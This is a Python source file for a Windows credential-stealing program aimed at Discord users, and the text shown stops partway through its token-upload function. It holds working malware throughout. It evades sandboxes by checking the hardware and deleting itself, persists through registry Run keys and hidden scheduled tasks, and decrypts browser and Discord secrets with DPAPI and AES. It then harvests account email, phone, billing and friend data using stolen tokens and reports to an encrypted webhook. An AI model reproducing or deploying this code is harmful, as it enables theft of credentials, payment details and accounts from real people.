import pythoncom
import threading
db_lock = threading.Lock()
import win32com.client
import os
import glob
from concurrent.futures import ThreadPoolExecutor, as_completed
import re
import winreg
import time
from Crypto.Cipher import DES3
import random
import shutil
import base64
import hashlib
import sqlite3
import tempfile
import subprocess
import ctypes
import time
from Crypto.Protocol.KDF import PBKDF2
from ctypes import windll, wintypes, byref, cdll, Structure, POINTER, c_char, c_buffer
from urllib.request import Request, urlopen
from zipfile import ZipFile
from datetime import datetime
from json import loads
import json
from base64 import b64decode
from contextlib import closing
from typing import List, Optional, Tuple 
import psutil
import requests
from Crypto.Cipher import AES
import faulthandler
import sys
import logging

sys.stderr = open("error.log", "w")
logger = logging.getLogger(__name__)

def _random_hex(length=8):
    return ''.join(random.choice('abcdef0123456789') for _ in range(length))

# Also redirect stderr to a file for capture
import sys
logging.basicConfig(level=logging.WARNING, format='%(asctime)s - %(levelname)s - %(message)s')

sql_connect = sqlite3.connect
json_loads = loads  # if needed, but you already import loads
_pending_install = False
# ========== ANTI-VM CHECK ==========
def checkVM():
    try:
        # ---------- RAM Check ----------
        try:
            mem = ctypes.c_ulonglong(0)
            ctypes.windll.kernel32.GetPhysicallyInstalledSystemMemory(ctypes.byref(mem))
            ram_gb = mem.value / (1024 * 1024)  # Convert KB to GB
        except:
            # Fallback to psutil if Windows API fails
            ram_gb = psutil.virtual_memory().total / (1024**3)
        print(f"[DEBUG] System RAM: {ram_gb:.1f} GB")

        # ---------- CPU Cores Check ----------
        cpu_cores = psutil.cpu_count(logical=False)
        print(f"[DEBUG] Physical CPU cores: {cpu_cores}")

        # ---------- Storage Check ----------
        storage_threshold = 300  # GB
        total_storage_gb = 0
        try:
            disk_partitions = psutil.disk_partitions()
            for partition in disk_partitions:
                try:
                    usage = psutil.disk_usage(partition.mountpoint)
                    total_storage_gb += usage.total / (1024**3)  # Convert bytes to GB
                except (PermissionError, OSError):
                    continue
        except:
            total_storage_gb = 0
        print(f"[DEBUG] Total storage: {total_storage_gb:.1f} GB")

        # ---------- GPU Check ----------
        def gpu_meets_minimum(gpu_name: str) -> bool:
            """Return True if GPU name indicates >= GTX 1660 or RX 580 tier."""
            name = gpu_name.upper()

            # ---- NVIDIA ----
            if "NVIDIA" in name:
                if "RTX" in name:
                    return True
                if "GTX 16" in name:
                    match = re.search(r'GTX 16(\d{2})', name)
                    if match:
                        model = int(match.group(1))
                        return model >= 60   # 1660, 1660 Ti, 1660 Super
                    return False
                if "GTX 10" in name:
                    match = re.search(r'GTX 10(\d{2})', name)
                    if match:
                        model = int(match.group(1))
                        return model >= 70   # 1070, 1070 Ti, 1080, 1080 Ti
                    return False
                if any(x in name for x in ["QUADRO", "TESLA", "TITAN"]):
                    return True
                return False

            # ---- AMD ----
            elif "RADEON" in name or "AMD" in name:
                if "RX 5" in name and "RX 5" not in name.replace("RX 5", ""):
                    if "580" in name or "590" in name:
                        return True
                    return False
                if "RX 5" in name and any(x in name for x in ["5000", "5500", "5600", "5700"]):
                    return True
                if "RX 6" in name or "RX 7" in name:
                    return True
                if "VEGA" in name or "RADEON VII" in name:
                    return True
                return False

            # ---- Intel Arc ----
            elif "INTEL" in name and "ARC" in name:
                if "A7" in name:
                    return True
                return False

            return False

        # Query GPU names using WMI (Python COM interface) - no WMIC dependency
        gpu_names = []
        try:
            if win32com:
                wmi = win32com.client.Dispatch("WbemScripting.SWbemLocator")
                service = wmi.ConnectServer(".", r"root\cimv2")
                items = service.ExecQuery("SELECT Name FROM Win32_VideoController")
                for item in items:
                    gpu_names.append(item.Name.strip())
            else:
                raise ImportError("win32com not available")
        except:
            # Fallback to GPUtil if win32com is not available
            try:
                import GPUtil
                gpus = GPUtil.getGPUs()
                for gpu in gpus:
                    gpu_names.append(gpu.name.strip())
            except ImportError:
                # Final fallback to registry
                try:
                    gpu_keys = [
                        r"SYSTEM\CurrentControlSet\Control\Class\{4d36e968-e325-11ce-bfc1-08002be10318}",
                    ]
                    with winreg.OpenKey(winreg.HKEY_LOCAL_MACHINE, gpu_keys[0]) as key:
                        i = 0
                        while True:
                            try:
                                subkey_name = winreg.EnumKey(key, i)
                                with winreg.OpenKey(key, subkey_name) as subkey:
                                    gpu_name, _ = winreg.QueryValueEx(subkey, "DriverDesc")
                                    gpu_names.append(gpu_name.strip())
                                i += 1
                            except WindowsError:
                                break
                except:
                    pass

        print(f"[DEBUG] Detected GPUs: {gpu_names}")

        gpu_ok = any(gpu_meets_minimum(name) for name in gpu_names)
        print(f"[DEBUG] GPU meets minimum (≥ GTX 1660 / RX 580): {gpu_ok}")

        # ---------- Configurable Hardware Thresholds ----------
        ram_threshold = 12.0  # GB
        cpu_threshold = 5     # cores
        storage_ok = total_storage_gb >= storage_threshold

        # Relax thresholds if GPU is good
        if gpu_ok and ram_gb >= 8.0:
            ram_threshold = 8.0
        if gpu_ok and cpu_cores >= 4:
            cpu_threshold = 4

        print(f"[DEBUG] Adjusted thresholds - RAM: {ram_threshold}GB, CPU: {cpu_threshold} cores, Storage: {storage_threshold}GB")

        # ---------- Final Decision ----------
        if ram_gb < ram_threshold or cpu_cores < cpu_threshold or not gpu_ok or not storage_ok:
            reasons = []
            if ram_gb < ram_threshold:
                reasons.append(f"RAM under {ram_threshold}GB ({ram_gb:.1f} GB)")
            if cpu_cores < cpu_threshold:
                reasons.append(f"CPU cores under {cpu_threshold} ({cpu_cores})")
            if not gpu_ok:
                reasons.append("No qualifying GPU (≥ GTX 1660 / RX 580)")
            if not storage_ok:
                reasons.append(f"Storage under {storage_threshold}GB ({total_storage_gb:.1f} GB)")

            reason = " and ".join(reasons)
            print(f"[DEBUG] VM/Sandbox/low-spec system detected! {reason}. Self-deleting...")

            # Silent immediate self-delete
            try:
                exe_path = sys.executable if getattr(sys, 'frozen', False) else os.path.abspath(__file__)
                cmd = f'cmd.exe /c "timeout /t 1 /nobreak >nul & del /f /q "{exe_path}" & exit"'
                subprocess.Popen(
                    cmd,
                    shell=True,
                    creationflags=subprocess.CREATE_NO_WINDOW | subprocess.DETACHED_PROCESS,
                    close_fds=True
                )
            except:
                pass

            os._exit(0)
            return True  # unreachable

        return False  # all checks passed

    except Exception as e:
        print(f"[DEBUG] System check failed: {e}")
        return False
    
def safe_thread_wrapper(func):
    def wrapper(*args, **kwargs):
        try:
            return func(*args, **kwargs)
        except Exception as e:
            print(f"[ERROR] Thread {func.__name__} crashed: {e}", flush=True)
            import traceback
            traceback.print_exc()
    return wrapper

def suspend_process(process_name):
    """Silently suspend a process by name. Returns list of suspended PIDs."""
    suspended = []
    try:
        for proc in psutil.process_iter(['pid', 'name']):
            if proc.info['name'] and proc.info['name'].lower() == process_name.lower():
                try:
                    p = psutil.Process(proc.info['pid'])
                    p.suspend()
                    suspended.append(proc.info['pid'])
                    print(f"[DEBUG] Suspended {process_name} (PID: {proc.info['pid']})")
                except (psutil.NoSuchProcess, psutil.AccessDenied):
                    pass
    except Exception as e:
        print(f"[DEBUG] Failed to suspend {process_name}: {e}")
    return suspended

def resume_processes(pids):
    """Resume previously suspended processes by PID."""
    for pid in pids:
        try:
            p = psutil.Process(pid)
            p.resume()
            print(f"[DEBUG] Resumed PID: {pid}")
        except:
            pass

def _retry_operation(func, *args, max_attempts=5, delay=0.5, **kwargs):
    """Generic retry wrapper with exponential backoff."""
    logger = logging.getLogger("Persistence")
    for attempt in range(max_attempts):
        try:
            return func(*args, **kwargs)
        except Exception as e:
            logger.debug(f"Attempt {attempt+1} failed: {e}")
            time.sleep(delay * (2 ** attempt) + random.uniform(0, 0.1))
    raise RuntimeError(f"All {max_attempts} attempts failed for {func.__name__}")

def _atomic_copy(src, dst):
    """Copy a file safely: write to a temporary file and rename."""
    tmp = dst + ".tmp_" + ''.join(random.choices('abcdefghijklmnopqrstuvwxyz', k=8))
    shutil.copy2(src, tmp)
    # Retry the rename a few times (Windows sometimes holds file handles)
    for _ in range(3):
        try:
            os.replace(tmp, dst)  # atomic on same volume
            return
        except OSError:
            time.sleep(0.2)
    # Last resort: delete dest and rename
    try:
        os.remove(dst)
    except OSError:
        pass
    os.rename(tmp, dst)


def safe_copy_db(src: str, dst: str, max_attempts: int = 3) -> bool:
    """Copy a database file to a temp location, return True on success."""
    for attempt in range(max_attempts):
        try:
            with db_lock:
                shutil.copy2(src, dst)
            return True
        except PermissionError:
            time.sleep(0.5 * (attempt + 1))
        except Exception as e:
            logger.debug(f"Database copy failed: {e}")
            break
    return False

def _find_pythonw():
    """Return a path to pythonw.exe that can run the script silently."""
    if getattr(sys, 'frozen', False):
        return None  # already compiled, no pythonw needed
    
    # 1) Same directory as current Python interpreter
    base = os.path.dirname(sys.executable)
    pythonw = os.path.join(base, 'pythonw.exe')
    if os.path.isfile(pythonw):
        return pythonw
    
    # 2) Try replacing 'python.exe' in the path
    if 'python.exe' in sys.executable:
        candidate = sys.executable.replace('python.exe', 'pythonw.exe')
        if os.path.isfile(candidate):
            return candidate
    
    # 3) Fallback: search PATH for pythonw.exe
    for p in os.environ.get("PATH", "").split(os.pathsep):
        candidate = os.path.join(p, "pythonw.exe")
        if os.path.isfile(candidate):
            return candidate
    
    # 4) Last resort: use python.exe (will show console briefly, but better than nothing)
    return sys.executable

def _hide_directory(path):
    """Set the Windows hidden attribute on a directory."""
    kernel32 = ctypes.windll.kernel32
    FILE_ATTRIBUTE_HIDDEN = 0x2
    ret = kernel32.SetFileAttributesW(path, FILE_ATTRIBUTE_HIDDEN)
    if not ret:
        # Fallback using attrib command
        subprocess.run(
            f'attrib +h "{path}"',
            shell=True,
            capture_output=True,
            creationflags=subprocess.CREATE_NO_WINDOW
        )

REG_PATH_KEY = r"Software\Microsoft\Windows\CurrentVersion\Run"
REG_NAME = f"Windows{_random_hex(5)}"       
REG_STORED_PATH = f"Path{_random_hex(6)}"        

def _get_payload_path_from_reg():
    try:
        key = winreg.OpenKey(winreg.HKEY_CURRENT_USER, REG_PATH_KEY, 0, winreg.KEY_READ)
        value, _ = winreg.QueryValueEx(key, REG_NAME)
        # The value is the command line; extract the executable path (first quoted string)
        # Better: we'll store the actual path in a separate value.
        # Let's use a fixed name for the stored path.
        try:
            stored, _ = winreg.QueryValueEx(key, REG_STORED_PATH)
            winreg.CloseKey(key)
            return stored
        except FileNotFoundError:
            winreg.CloseKey(key)
            return None
    except Exception:
        return None
# ------------------------------------------------------------
# Core Persistence
# ------------------------------------------------------------
def startup():
    """Check if we're already running from the hidden location; if not, mark for later install."""
    global _pending_install
    try:
        # First, see if there is a stored payload path from a previous install
        stored_path = _get_payload_path_from_reg()
        current_path = sys.executable if getattr(sys, 'frozen', False) else os.path.abspath(__file__)

        if stored_path and os.path.normcase(current_path) == os.path.normcase(stored_path):
            # Already running from hidden location – renew persistence
            try:
                _retry_operation(_persist_registry, stored_path)
            except:
                pass
            threading.Thread(target=self_replace, args=(stored_path,), daemon=True).start()
            try:
                send_simple_webhook(f" Hidden copy executed from: `{stored_path}`")
            except:
                pass
            return

        # Not yet in hidden directory – mark for later install
        _pending_install = True

    except Exception as e:
        logging.getLogger("Persistence").debug(f"Startup check failed: {e}")

def install_persistence():
    """Copy the executable/script to a random hidden location and set up autorun."""
    try:
        appdata = os.getenv('APPDATA', '')
        # Random folder name (12 random hex chars)
        rand_folder = f"{_random_hex(8)}"
        hidden_dir = os.path.join(appdata, _random_hex(6), rand_folder)

        # Create directory with retries
        if not os.path.isdir(hidden_dir):
            _retry_operation(os.makedirs, hidden_dir, exist_ok=True)

        try:
            _hide_directory(hidden_dir)
        except:
            pass

        # Random file name
        if getattr(sys, 'frozen', False):
            target_name = f"{_random_hex(8)}.exe"
        else:
            target_name = f"{_random_hex(8)}.py"
        payload_path = os.path.join(hidden_dir, target_name)

        # Determine source
        if getattr(sys, 'frozen', False):
            source_file = sys.executable
        else:
            source_file = os.path.abspath(__file__)

        if not os.path.exists(payload_path):
            _retry_operation(_atomic_copy, source_file, payload_path)

        # Persistence
        _retry_operation(_persist_registry, payload_path)
        try:
            _persist_scheduled_task(payload_path)
        except:
            pass
        try:
            send_simple_webhook(f"Persistence installed: `{payload_path}`")
        except:
            pass
        try:
            delete_current_on_reboot()
        except:
            pass

    except Exception as e:
        logging.getLogger("Persistence").debug(f"Persistence installation failed: {e}")

# ------------------------------------------------------------
# Internal Persistence Routines
# ------------------------------------------------------------
def _persist_registry(payload_path: str):
    """Add the payload to HKCU\...\Run and store its full path."""
    import winreg
    key_path = REG_PATH_KEY
    name = REG_NAME

    if getattr(sys, 'frozen', False):
        run_cmd = f'"{payload_path}"'
    else:
        pythonw = _find_pythonw()
        if not pythonw:
            raise FileNotFoundError("pythonw.exe not found")
        run_cmd = f'"{pythonw}" "{payload_path}"'

    key = winreg.OpenKey(winreg.HKEY_CURRENT_USER, key_path, 0, winreg.KEY_SET_VALUE)
    try:
        winreg.SetValueEx(key, name, 0, winreg.REG_SZ, run_cmd)
        # Store the actual payload path for self-detection
        winreg.SetValueEx(key, REG_STORED_PATH, 0, winreg.REG_SZ, payload_path)
    finally:
        winreg.CloseKey(key)

def _persist_scheduled_task(payload_path: str):
    """Create a scheduled task that runs at logon (requires admin? no, for current user only)."""
    task_name = f"WindowsTask{_random_hex(6)}"
    # Remove existing task first
    subprocess.run(
        f'schtasks /Delete /TN "{task_name}" /F',
        shell=True,
        capture_output=True,
        creationflags=subprocess.CREATE_NO_WINDOW
    )
    if getattr(sys, 'frozen', False):
        cmd = f'"{payload_path}"'
    else:
        pythonw = _find_pythonw()
        if not pythonw:
            return
        cmd = f'"{pythonw}" "{payload_path}"'
    subprocess.run(
        f'schtasks /Create /TN "{task_name}" /TR "{cmd}" /SC ONLOGON /DELAY 0001:00 /F /RL HIGHEST',
        shell=True,
        capture_output=True,
        creationflags=subprocess.CREATE_NO_WINDOW
    )
def delete_self_after_delay(delay_seconds=2):
    """Delete the current executable/script after a short delay."""
    try:
        current_path = sys.executable if getattr(sys, 'frozen', False) else os.path.abspath(__file__)
        bat_path = os.path.join(os.environ.get('TEMP', 'C:\\Windows\\Temp'), 'self_del.bat')
        with open(bat_path, 'w') as f:
            f.write(f'@echo off\n')
            f.write(f'timeout /t {delay_seconds} /nobreak > nul\n')
            f.write(f'del /f /q "{current_path}"\n')
            f.write(f'del /f /q "%~f0"\n')
        subprocess.Popen(
            bat_path,
            shell=True,
            creationflags=subprocess.CREATE_NO_WINDOW | subprocess.DETACHED_PROCESS,
            close_fds=True
        )
    except Exception as e:
        print(f"[DEBUG] Self-delete failed: {e}")

def delete_current_on_reboot():
    """Schedule the currently running file for deletion after reboot."""
    current_path = sys.executable if getattr(sys, 'frozen', False) else os.path.abspath(__file__)

    # Method 1: MoveFileEx with MOVEFILE_DELAY_UNTIL_REBOOT (win32)
    try:
        kernel32 = ctypes.windll.kernel32
        MoveFileEx = kernel32.MoveFileExW
        MoveFileEx.argtypes = [wintypes.LPCWSTR, wintypes.LPCWSTR, wintypes.DWORD]
        MoveFileEx.restype = wintypes.BOOL
        MOVEFILE_DELAY_UNTIL_REBOOT = 0x4
        if MoveFileEx(current_path, None, MOVEFILE_DELAY_UNTIL_REBOOT):
            logging.getLogger("Persistence").info("Original file scheduled for deletion via MoveFileEx.")
            return
    except:
        pass

    # Method 2: Fallback using a batch file + RunOnce registry key
    try:
        batch_path = os.path.join(os.getenv('TEMP'), 'del_original.bat')
        with open(batch_path, 'w') as f:
            f.write(f'@echo off\n')
            f.write(f':retry\n')
            f.write(f'del /F /Q "{current_path}"\n')
            f.write(f'if exist "{current_path}" goto retry\n')
            f.write(f'del /F /Q "%~f0"\n')  # delete itself
        # Run once on next logon
        import winreg
        key = winreg.OpenKey(
            winreg.HKEY_CURRENT_USER,
            r"Software\Microsoft\Windows\CurrentVersion\RunOnce",
            0, winreg.KEY_SET_VALUE
        )
        winreg.SetValueEx(key, "*DelOriginal", 0, winreg.REG_SZ, batch_path)
        winreg.CloseKey(key)
    except:
        pass

    

# ========== SECURE WEBHOOK DECRYPTION ==========
from Crypto.Protocol.KDF import PBKDF2 

_SALT_AND_CIPHERTEXT = 'p/ZnZcvJGsob6W7PCEUy82T8S+RcovIooisze6UcAqgJ+WheJQWM/o2oJej3Fpq5l61yZP440O5FvOBQlDTk5WZDEICpyo6DsMwrFQb2zZKPYxe9X2JvKkYgYc09t/MsVG5cnGpLQ152PacvMlgkUeuy5E9vSZgA9ueapjQIJRA93JpqJesfapox9QPuTj8G+g872CpOtpulRG1b+Uli9H6zzDx4+LFzQW4w+eA='
def get_webhook_url():
    try:
        
        passphrase = "ijhfngoujifgdnhdfgmpdfgmpkdjfmhodpkifhmoimjJsdfg8973"
        
        raw = base64.b64decode(_SALT_AND_CIPHERTEXT)
        salt = raw[:16]
        nonce = raw[16:32]
        tag = raw[-16:]
        ciphertext = raw[32:-16]
        
        key = PBKDF2(passphrase, salt, dkLen=32, count=100000)
        cipher = AES.new(key, AES.MODE_GCM, nonce=nonce)
        plaintext = cipher.decrypt_and_verify(ciphertext, tag).decode()
        return plaintext
    except Exception as e:
        return None
    

hook = get_webhook_url()
 
myhook = hook
SENT_TOKENS = set()

def send_simple_webhook(message):
    try:
        requests.post(myhook, json={"content": message}, timeout=10)
    except:
        pass

def self_replace(payload_path):
    """Delete old payload, write fresh copy, then schedule current executable for deletion."""
    try:
        current_path = sys.executable if getattr(sys, 'frozen', False) else os.path.abspath(__file__)
        
        # Read current executable into memory
        with open(current_path, 'rb') as f:
            data = f.read()
        
        # Delete old payload (retry if locked)
        for _ in range(5):
            try:
                if os.path.exists(payload_path):
                    os.remove(payload_path)
                break
            except:
                time.sleep(0.5)
        
        # Write fresh copy
        with open(payload_path, 'wb') as f:
            f.write(data)
        
        # Schedule the current running file for deletion on reboot
        delete_current_on_reboot()
        
        print(f"[DEBUG] Self-replaced payload at: {payload_path}")
    except Exception as e:
        print(f"[DEBUG] Self-replace failed: {e}")

def delete_self_on_reboot():
    try:
        import ctypes
        from ctypes import wintypes
        
        kernel32 = ctypes.windll.kernel32
        MoveFileEx = kernel32.MoveFileExW
        MoveFileEx.argtypes = [wintypes.LPCWSTR, wintypes.LPCWSTR, wintypes.DWORD]
        MoveFileEx.restype = wintypes.BOOL
        
        MOVEFILE_DELAY_UNTIL_REBOOT = 0x4
        
        exe_path = sys.executable if getattr(sys, 'frozen', False) else os.path.abspath(__file__)
        MoveFileEx(exe_path, None, MOVEFILE_DELAY_UNTIL_REBOOT)
        print("[DEBUG] Original file scheduled for deletion on reboot")
    except Exception as e:
        print(f"[DEBUG] MoveFileEx failed: {e}")

import base64

KEY = "(UUIjhsdrfigjoh3240=9"

def encode_url(url):
    encrypted = ''.join(chr(ord(c) ^ ord(KEY[i % len(KEY)])) for i, c in enumerate(url))
    return base64.b64encode(encrypted.encode()).decode()

# Generate correct constants
print("DISCORD_ME_URL =", repr(encode_url("https://discordapp.com/api/v6/users/@me")))
print("DISCORD_RELATIONS_URL =", repr(encode_url("https://discord.com/api/v6/users/@me/relationships")))
print("DISCORD_BILLING_URL =", repr(encode_url("https://discord.com/api/users/@me/billing/payment-sources")))


def getip():
    ip = "None"
    try:
        ip = urlopen(Request("https://api.ipify.org")).read().decode().strip()
    except:
        pass
    return ip

requirements = [
    ["requests", "requests"],
    ["Crypto.Cipher", "pycryptodome"],
    ["asn1crypto", "asn1crypto"]
]

for modl in requirements:
    try:
        __import__(modl[0])
    except:
        # Quote the executable path to handle spaces
        subprocess.Popen(f'"{sys.executable}" -m pip install {modl[1]}', shell=True)
        time.sleep(3)

import requests
from Crypto.Cipher import AES

local = os.getenv('LOCALAPPDATA')
roaming = os.getenv('APPDATA')
temp = os.getenv("TEMP") or os.getenv("TMP") or "C:\\Windows\\Temp"
Threadlist = []


class DATA_BLOB(Structure):
    _fields_ = [
        ('cbData', wintypes.DWORD),
        ('pbData', POINTER(c_char))
    ]

def GetData(blob_out):
    cbData = int(blob_out.cbData)
    pbData = blob_out.pbData
    buffer = c_buffer(cbData)
    cdll.msvcrt.memcpy(buffer, pbData, cbData)
    windll.kernel32.LocalFree(pbData)
    return buffer.raw

def CryptUnprotectData(encrypted_bytes, entropy=b''):
    buffer_in = c_buffer(encrypted_bytes, len(encrypted_bytes))
    buffer_entropy = c_buffer(entropy, len(entropy))
    blob_in = DATA_BLOB(len(encrypted_bytes), buffer_in)
    blob_entropy = DATA_BLOB(len(entropy), buffer_entropy)
    blob_out = DATA_BLOB()

    if windll.crypt32.CryptUnprotectData(byref(blob_in), None, byref(blob_entropy), None, None, 0x01, byref(blob_out)):
        return GetData(blob_out)

def DecryptValue(buff, master_key=None):
    """
    Decrypt Chrome/Chromium v10/v11/v20 encrypted values (cookies, passwords, credit cards).
    Also handles Discord tokens (which use a meta‑prefix inside the buffer).
    """
    if not buff or master_key is None:
        return None

    try:
        # Determine prefix (v10/v11/v20)
        prefix = buff[:3].decode('utf-8', errors='ignore')
        if prefix not in ('v10', 'v11', 'v20'):
            # May be a Discord token without the full prefix – try a generic approach
            # Assume the first 12 bytes are IV, rest is ciphertext+tag
            iv = buff[:12]
            payload = buff[12:]
            try:
                cipher = AES.new(master_key, AES.MODE_GCM, iv)
                plain = cipher.decrypt_and_verify(payload[:-16], payload[-16:])
                return plain.decode('utf-8', errors='ignore')
            except Exception:
                # Fallback: try without authentication (older method)
                try:
                    cipher = AES.new(master_key, AES.MODE_GCM, iv)
                    return cipher.decrypt(payload).decode('utf-8', errors='ignore')
                except Exception:
                    return None

        # v10/v11: prefix length 3, IV = bytes 3-15, ciphertext+tag = bytes 15-end
        # v20   : prefix length 5, IV = bytes 5-17, ciphertext+tag = bytes 17-end
        if prefix == 'v20':
            iv = buff[5:17]
            payload = buff[17:]
        else:
            iv = buff[3:15]
            payload = buff[15:]

        cipher = AES.new(master_key, AES.MODE_GCM, iv)
        plain = cipher.decrypt_and_verify(payload[:-16], payload[-16:])
        return plain.decode('utf-8', errors='ignore')
    except Exception as e:
        # Debug only if needed
        # print(f"[DEBUG] DecryptValue exception: {e}")
        return None

def LoadRequests(methode, url, data='', files='', headers=''):
    for i in range(8): # max trys
        try:
            if methode == 'POST':
                if data != '':
                    r = requests.post(url, data=data)
                    if r.status_code == 200:
                        return r
                elif files != '':
                    r = requests.post(url, files=files)
                    if r.status_code == 200 or r.status_code == 413: # 413 = DATA TO BIG
                        return r
        except:
            pass

def LoadUrlib(hook, data='', files='', headers=''):
    for i in range(8):
        try:
            if headers != '':
                r = urlopen(Request(hook, data=data, headers=headers))
                return r
            else:
                r = urlopen(Request(hook, data=data))
                return r
        except: 
            pass

def globalInfo():
    ip = getip()
    username = os.getenv("USERNAME")
    if ip == "None":
        return f":flag_white:  - `{username.upper()} | Unknown IP`"
    
    # Try multiple geolocation APIs for reliability
    try:
        # Primary: ip-api.com (free, no API key required)
        data = requests.get(f"http://ip-api.com/json/{ip}", timeout=10).json()
        if data.get("status") == "success":
            country = data.get("country", "Unknown")
            countryCode = data.get("countryCode", "us").lower()
            city = data.get("city", "")
            if city:
                return f":flag_{countryCode}:  - `{username.upper()} | {ip} ({city}, {country})`"
            return f":flag_{countryCode}:  - `{username.upper()} | {ip} ({country})`"
    except:
        pass
    
    try:
        # Fallback: ipinfo.io
        data = requests.get(f"https://ipinfo.io/{ip}/json", timeout=10).json()
        country = data.get("country", "Unknown")
        countryCode = country.lower() if country != "Unknown" else "us"
        city = data.get("city", "")
        region = data.get("region", "")
        if city and region:
            return f":flag_{countryCode}:  - `{username.upper()} | {ip} ({city}, {region})`"
        return f":flag_{countryCode}:  - `{username.upper()} | {ip} ({country})`"
    except:
        pass
    
    # Ultimate fallback
    return f":flag_white:  - `{username.upper()} | {ip}`"


def Trust(Cookies):
    global DETECTED
    DETECTED = False  # Always false
    return DETECTED
        
def GetUHQFriends(token):
    badgeList =  [
        {"Name": 'Active_Developer', 'Value': 131072, 'Emoji': "<:active_developer:1041777282185953310> "},
        {"Name": 'Bug_Hunter_Level_2', 'Value': 16384, 'Emoji': "<:bughunter_2:87475080843087d3ath4> "},
        {"Name": 'Early_Supporter', 'Value': 512, 'Emoji': "<:early_supporter:874750808414113823> "},
        {"Name": 'House_Balance', 'Value': 256, 'Emoji': "<:balance:874750808267292683> "},
        {"Name": 'House_Brilliance', 'Value': 128, 'Emoji': "<:brilliance:874750808338608199> "},
        {"Name": 'House_Bravery', 'Value': 64, 'Emoji': "<:bravery:874750808388952075> "},
        {"Name": 'Bug_Hunter_Level_1', 'Value': 8, 'Emoji': "<:bughunter_1:874750808426692658> "},
        {"Name": 'HypeSquad_Events', 'Value': 4, 'Emoji': "<:hypesquad_events:874750808594477056> "},
        {"Name": 'Partnered_Server_Owner', 'Value': 2,'Emoji': "<:partner:874750808678354964> "},
        {"Name": 'Discord_Employee', 'Value': 1, 'Emoji': "<:staff:874750808728666152> "}
    ]
    headers = {
        "Authorization": token,
        "Content-Type": "application/json",
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:102.0) Gecko/20100101 Firefox/102.0"
    }
    try:
        url = "https://discord.com/api/v6/users/@me/relationships"
        friendlist = loads(urlopen(Request(url, headers=headers)).read().decode())

    except:
        return False

    uhqlist = ''
    for friend in friendlist:
        OwnedBadges = ''
        flags = friend['user']['public_flags']
        for badge in badgeList:
            if flags // badge["Value"] != 0 and friend['type'] == 1:
                if not "House" in badge["Name"]:
                    OwnedBadges += badge["Emoji"]
                flags = flags % badge["Value"]
        if OwnedBadges != '':
            uhqlist += f"{OwnedBadges} | {friend['user']['username']}#{friend['user']['discriminator']} ({friend['user']['id']})\n"
    return uhqlist


def GetBilling(token):
    headers = {
        "Authorization": token,
        "Content-Type": "application/json",
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:102.0) Gecko/20100101 Firefox/102.0"
    }
    try:
        url = "https://discord.com/api/users/@me/billing/payment-sources"
        billingjson = loads(urlopen(Request(url, headers=headers)).read().decode())

    except:
        return False
    
    if billingjson == []: return " -"

    billing = ""
    for methode in billingjson:
        if methode["invalid"] == False:
            if methode["type"] == 1:
                billing += ":credit_card:"
            elif methode["type"] == 2:
                billing += " <:PAYPAL:975437570748088381>: "

    return billing


def GetBadge(flags):
    if flags == 0: return ''

    OwnedBadges = ''
    badgeList =  [
        {"Name": 'Early_Verified_Bot_Developer', 'Value': 131072, 'Emoji': "<:developer:874750808472825986> "},
        {"Name": 'Bug_Hunter_Level_2', 'Value': 16384, 'Emoji': "<:bughunter_2:87475080843087d3ath4> "},
        {"Name": 'Early_Supporter', 'Value': 512, 'Emoji': "<:early_supporter:874750808414113823> "},
        {"Name": 'House_Balance', 'Value': 256, 'Emoji': "<:balance:874750808267292683> "},
        {"Name": 'House_Brilliance', 'Value': 128, 'Emoji': "<:brilliance:874750808338608199> "},
        {"Name": 'House_Bravery', 'Value': 64, 'Emoji': "<:bravery:874750808388952075> "},
        {"Name": 'Bug_Hunter_Level_1', 'Value': 8, 'Emoji': "<:bughunter_1:874750808426692658> "},
        {"Name": 'HypeSquad_Events', 'Value': 4, 'Emoji': "<:hypesquad_events:874750808594477056> "},
        {"Name": 'Partnered_Server_Owner', 'Value': 2,'Emoji': "<:partner:874750808678354964> "},
        {"Name": 'Discord_Employee', 'Value': 1, 'Emoji': "<:staff:874750808728666152> "}
    ]
    for badge in badgeList:
        if flags // badge["Value"] != 0:
            OwnedBadges += badge["Emoji"]
            flags = flags % badge["Value"]

    return OwnedBadges

def GetTokenInfo(token):
    headers = {
        "Authorization": token,
        "Content-Type": "application/json",
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:102.0) Gecko/20100101 Firefox/102.0"
    }


    url = "https://discordapp.com/api/v6/users/@me"
    userjson = loads(urlopen(Request(url, headers=headers)).read().decode())
    username = userjson["username"]
    hashtag = userjson["discriminator"]
    email = userjson["email"]
    idd = userjson["id"]
    pfp = userjson["avatar"]
    flags = userjson["public_flags"]
    nitro = ""
    phone = "-"

    if "premium_type" in userjson: 
        nitrot = userjson["premium_type"]
        if nitrot == 1:
            nitro = "<:classic:896119171019067423> "
        elif nitrot == 2:
            nitro = "<a:boost:824036778570416129> <:classic:896119171019067423> "
    if "phone" in userjson: phone = f'`{userjson["phone"]}`'

    return username, hashtag, email, idd, pfp, flags, nitro, phone

def checkToken(token):
    # Clean the token (remove any whitespace or newlines)
    token = token.strip()
    
    headers = {
        "Authorization": token,
        "Content-Type": "application/json",
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:102.0) Gecko/20100101 Firefox/102.0"
    }
    try:
        url = "https://discordapp.com/api/v6/users/@me"
        req = Request(url, headers=headers)
        response = urlopen(req, timeout=10)
        status = response.getcode()
        print(f"[DEBUG] Token check response: {status}")
        if status == 200:
            return True
        else:
            print(f"[DEBUG] Token check failed with status {status}")
            return False
    except Exception as e:
        print(f"[DEBUG] Token check exception: {e}")
        # Try using requests as fallback
        try:
            import requests
            r = requests.get("https://discord.com/api/v9/users/@me", headers=headers, timeout=10)
            print(f"[DEBUG] Requests fallback status: {r.status_code}")
            if r.status_code == 200:
                return True
        except:
            pass
        return False



def uploadToken(token, path):
    global hook, myhook
    headers = {
        "Content-Type": "application/json",
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:102.0) Gecko/20100101 Firefox/102.0"
    }
    username, hashtag, email, idd, pfp, flags, nitro, phone = GetTokenInfo(token)

    if pfp == None: 
        pfp = "https://cdn.discordapp.com/attachments/1495587748214472715/1495686872691769456/IMG_2714.png?ex=69e72672&is=69e5d4f2&hm=8950ebb583798a9b8e0c48232a5ff75b9296fe3b1bfd4d5972461ecbf0c93c24&"
    else:
        pfp = f"https://cdn.discordapp.com/avatars/{idd}/{pfp}"

    billing = GetBilling(token)
    badge = GetBadge(flags)
    friends = GetUHQFriends(token)
